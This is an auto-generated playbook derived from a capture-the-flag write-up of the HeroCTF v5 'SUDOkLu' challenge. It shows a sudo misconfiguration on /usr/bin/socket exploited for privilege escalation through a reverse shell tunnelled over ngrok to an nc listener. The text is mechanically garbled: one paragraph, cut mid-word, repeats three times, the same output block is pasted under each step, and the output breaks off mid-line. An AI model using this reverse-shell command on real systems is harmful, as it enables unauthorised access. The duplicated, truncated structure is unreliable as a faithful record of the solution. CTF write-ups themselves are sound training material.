# SUDOkLu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0992644B8D43DAB0`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/System/SUDOkLu/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/System/SUDOkLu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

199 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

199 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for SUDOkLu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)

## Tools

netcat

## Phases

### enumeration: Enumeration

In this challenge, we can SSH into user user: In /etc/passwd and /home directory, there's a privilegeduser: Our goal is to access privilegeduser home directory and read the flag. One of the common privilege escalation in Linux is Sudo permission: As you can see, user privilegeduser can run /usr/bin/socket without password. According to GTFOBins, we can get a reverse shell! To do so, we first fire up a port forwarding service, like Ngrok: (This is because the instance machine can't reach to our l

```bash
user@sudoklu:~$ sudo -l
Matching Defaults entries for user on sudoklu:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User user may run the following commands on sudoklu:
    (privilegeduser) NOPASSWD: /usr/bin/socket
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:15:23(HKT)]
└> ssh user@dyn-03.heroctf.fr -p 12297     
[...]
user@dyn-03.heroctf.fr's password: 
<REDACTED_SECRET>
user@sudoklu:~$ whoami;hostname;id
user
sudoklu
uid=1000(user) gid=1000(user) groups=1000(user)
...
user@sudoklu:~$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
user:x:1000:1000:,,,:/home/user:/bin/bash
privilegeduser:x:1001:1001:,,,:/home/privilegeduser:/bin/bash
user@sudoklu:~$ ls -lah /home
total 20K
drwxr-xr-x 1 root           root           4.0K May 12 10:35 .
drwxr-xr-x 1 root           root           4.0K May 13 08:15 ..
drwxr-x--- 1 privilegeduser privilegeduser 4.0K May 12 10:36 privilegeduser
drwxr-x--- 1 user           user           4.0K May 13 08:15 user
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:19:27(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:18001 -> localhost:4444
[...]
...
privilegeduser@sudoklu:/home/user$ cd ~
cd ~
privilegeduser@sudoklu:~$ ls -lah
ls -lah
total 28K
drwxr-x--- 1 privilegeduser privilegeduser 4.0K May 12 10:36 .
drwxr-xr-x 1 root           root           4.0K May 12 10:35 ..
lrwxrwxr

### enumeration: Enumeration (command 2)

In this challenge, we can SSH into user user: In /etc/passwd and /home directory, there's a privilegeduser: Our goal is to access privilegeduser home directory and read the flag. One of the common privilege escalation in Linux is Sudo permission: As you can see, user privilegeduser can run /usr/bin/socket without password. According to GTFOBins, we can get a reverse shell! To do so, we first fire up a port forwarding service, like Ngrok: (This is because the instance machine can't reach to our l

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:19:39(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:15:23(HKT)]
└> ssh user@dyn-03.heroctf.fr -p 12297     
[...]
user@dyn-03.heroctf.fr's password: 
<REDACTED_SECRET>
user@sudoklu:~$ whoami;hostname;id
user
sudoklu
uid=1000(user) gid=1000(user) groups=1000(user)
...
user@sudoklu:~$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
user:x:1000:1000:,,,:/home/user:/bin/bash
privilegeduser:x:1001:1001:,,,:/home/privilegeduser:/bin/bash
user@sudoklu:~$ ls -lah /home
total 20K
drwxr-xr-x 1 root           root           4.0K May 12 10:35 .
drwxr-xr-x 1 root           root           4.0K May 13 08:15 ..
drwxr-x--- 1 privilegeduser privilegeduser 4.0K May 12 10:36 privilegeduser
drwxr-x--- 1 user           user           4.0K May 13 08:15 user
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:19:27(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:18001 -> localhost:4444
[...]
...
privilegeduser@sudoklu:/home/user$ cd ~
cd ~
privilegeduser@sudoklu:~$ ls -lah
ls -lah
total 28K
drwxr-x--- 1 privilegeduser privilegeduser 4.0K May 12 10:36 .
drwxr-xr-x 1 root           root           4.0K May 12 10:35 ..
lrwxrwxr

### enumeration: Enumeration (command 3)

In this challenge, we can SSH into user user: In /etc/passwd and /home directory, there's a privilegeduser: Our goal is to access privilegeduser home directory and read the flag. One of the common privilege escalation in Linux is Sudo permission: As you can see, user privilegeduser can run /usr/bin/socket without password. According to GTFOBins, we can get a reverse shell! To do so, we first fire up a port forwarding service, like Ngrok: (This is because the instance machine can't reach to our l

```bash
user@sudoklu:~$ sudo -u privilegeduser /usr/bin/socket -qvp '/bin/bash -i' 0.tcp.ap.ngrok.io 18001
inet: connected to 0.tcp.ap.ngrok.io port 18001
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:15:23(HKT)]
└> ssh user@dyn-03.heroctf.fr -p 12297     
[...]
user@dyn-03.heroctf.fr's password: 
<REDACTED_SECRET>
user@sudoklu:~$ whoami;hostname;id
user
sudoklu
uid=1000(user) gid=1000(user) groups=1000(user)
...
user@sudoklu:~$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
user:x:1000:1000:,,,:/home/user:/bin/bash
privilegeduser:x:1001:1001:,,,:/home/privilegeduser:/bin/bash
user@sudoklu:~$ ls -lah /home
total 20K
drwxr-xr-x 1 root           root           4.0K May 12 10:35 .
drwxr-xr-x 1 root           root           4.0K May 13 08:15 ..
drwxr-x--- 1 privilegeduser privilegeduser 4.0K May 12 10:36 privilegeduser
drwxr-x--- 1 user           user           4.0K May 13 08:15 user
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/SUDOkLu)-[2023.05.13|16:19:27(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:18001 -> localhost:4444
[...]
...
privilegeduser@sudoklu:/home/user$ cd ~
cd ~
privilegeduser@sudoklu:~$ ls -lah
ls -lah
total 28K
drwxr-x--- 1 privilegeduser privilegeduser 4.0K May 12 10:36 .
drwxr-xr-x 1 root           root           4.0K May 12 10:35 ..
lrwxrwxr

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/System/SUDOkLu/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/System/SUDOkLu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
